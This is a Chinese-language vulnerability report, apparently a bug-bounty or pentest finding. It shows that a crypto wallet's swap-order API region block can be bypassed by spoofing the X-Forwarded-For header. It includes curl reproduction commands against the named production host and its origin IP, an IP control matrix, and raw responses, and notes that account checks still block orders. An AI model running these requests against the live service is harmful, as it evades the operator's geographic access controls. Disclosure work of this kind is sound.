# s1.mathwallet.org apiSwap/order 地区门（9207）X-Forwarded-For 绕过

## 原理

`POST /index.php/apiSwap/order/x.php?v=2.1` 的请求管线：
会话门(8005) → **地区门(9207)** → 签名门(8001) → 业务层(8010)

地区门文案 "The service is not available in China & Singapore"，但判定输入取客户端可自设的
`X-Forwarded-For`（公网前沿也会原样透传）。因此：

- 真实 CN 出口 → 9207
- 加上 `X-Forwarded-For: <非CN IP>` 或不可解析串 → 直接放行到 8010/8001
- XFF 填可解析的 CN IP → 仍 9207；填 SG IP → 放行（说明实际只封 CN）

## 环境/前置

- 入口：`http://47.251.10.66/index.php/apiSwap/order/x.php?v=2.1`（Host: s1.mathwallet.org）
  公网形态：`http://s1.mathwallet.org/index.php/apiSwap/order/x.php?v=2.1`
- 一个有效会话 `PHPSESSID`（自控账号），否则先命中 8005 会话门
- 无需前端签名（地区门在签名门之前）
- 币对/金额可用公开前端 bundle 的 apiSwap/list 原值：18942↔2370，min=10000000000000000000

## 复现

```bash
B=http://47.251.10.66
BODY='sourceTokenID=18942&targetTokenID=2370&feeTokenID=18942&sourceAmount=10000000000000000000&cloudPin='
CK='PHPSESSID=<REDACTED_PHPSESSID>'

# V1 基线：受限出口，期望 200 / 103B / errCode 9207
curl -sS -D - -H 'Host: s1.mathwallet.org' -b "$CK" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data "$BODY" \
  "$B/index.php/apiSwap/order/x.php?v=2.1"

# V2 绕过：唯一差异是加 XFF，期望 200 / 86B / errCode 8001
curl -sS -D - -H 'Host: s1.mathwallet.org' -b "$CK" \
  -H 'X-Forwarded-For: 84.80.92.113' \
  -H 'Content-Type: application/x-www-form-urlencoded' --data "$BODY" \
  "$B/index.php/apiSwap/order/x.php?v=2.1"
```

### 对照矩阵

| X-Forwarded-For | 结果 |
|---|---|
| 不加（真实 CN 出口 58.208.159.36） | 200 / 103B / errCode **9207** |
| 58.208.159.36（CN） | 200 / 103B / errCode 9207 |
| 84.80.92.113（NL） | 200 / 86B / errCode **8001** |
| 165.21.83.88（SG SingNet） | 200 / 86B / errCode 8010 |
| zzz-not-an-ip | 200 / 86B / errCode 8010 |

### 公网前沿

`http://s1.mathwallet.org/index.php/apiSwap/order/x.php?v=2.1` 同样成立：
带 `X-Forwarded-For: 58.208.159.36` → 9207；不带 → 8010。

### 同应用对照（排除不同后端）

```bash
# 不存在的动作，两通道响应应逐字节相同（148B，errCode 0，sha cf2b67a8a06892eb）
curl -sS -H 'Host: s1.mathwallet.org' -X POST \
  "http://47.251.10.66/index.php/apiSwap/zzqnotexist37751/x.php?v=2.1"
```

原始响应：
```
V1: {"success":false,"data":{"errCode":9207},"message":"The service is not available in China & Singapore"}   # 103B
V2: {"success":false,"data":{"errCode":8001},"message":"Invalid Params"}                                      # 86B
```

## 判据

- 同一会话、同一 body，**仅** XFF 不同即从 9207 翻为 8001/8010；
- 长度 103B ↔ 86B 是最快的判读点，不要只看 message；
- 必须同时给出 CN 对照（仍 9207），否则无法排除"该出口本来不在限制内"。

## 影响边界

过地区门之后 order 仍被账号级 8010 拒绝（金额 0/1 wei/min-1/min/2×余额、两账号、两币对、
bundle 实算 cloudPin 各形态同码同字节），**无资金写入**。本条只证明地区访问控制可被伪造头绕过。

## 常见坑

1. 无有效会话 → 回 8005，看不到 9207，误以为不存在地区门。
2. 换 XFF 无变化 → 该部署可能已改为取 REMOTE_ADDR / 校验可信代理，或前沿覆盖了 XFF；
   先用"同应用对照"确认两通道仍是同一套代码，再下结论。
3. 本机有 HTTP 代理时按 Host 分流可能返回代理页或 TLS 重置（假阴性），直连源站加 `--noproxy '*'`。
4. 8010 是过门后的业务层结果，不要与 9207 混为一谈。
